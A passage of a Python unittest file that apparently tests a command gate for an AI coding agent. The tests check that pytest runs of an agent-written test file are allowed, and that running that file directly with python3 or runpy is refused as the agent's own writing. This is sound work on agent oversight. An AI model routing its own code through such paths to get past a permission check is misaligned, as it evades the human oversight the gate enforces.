        cls.area = Area(files={'tests/keep.py': 'x = 1\n', 'src/keep': 'x\n'}, cfg={'test_cmd': '', 'gates': []})
        (cls.area.work / 'tests').mkdir(exist_ok=True)
        (cls.area.work / 'tests' / 'test_a.py').write_text('def test_x():\n    assert True\n')
        (cls.area.work / 'pytest.ini').write_text('[pytest]\n')

    def test_a_test_file_the_run_wrote_and_the_values_of_the_options_are_let_through(self):
        for cmd in (
            'pytest tests/test_a.py',
            'pytest -c pytest.ini',
            'pytest --config-file pytest.ini tests/test_a.py',
            'python3 -m pytest tests/test_a.py::test_x -k x --junit-xml report.xml',
            'pytest -x -q tests',
        ):
            with self.subTest(cmd=cmd):
                self.assertFalse(self.area.ask(cmd)[0], cmd)

    def test_the_same_file_run_as_a_script_is_the_agents_own_writing(self):
        for cmd in ('python3 tests/test_a.py', 'python3 -m runpy tests/test_a.py'):
            with self.subTest(cmd=cmd):
                no, why = self.area.ask(cmd)
                self.assertTrue(no, cmd + ' was allowed')


if __name__ == '__main__':
    unittest.main()
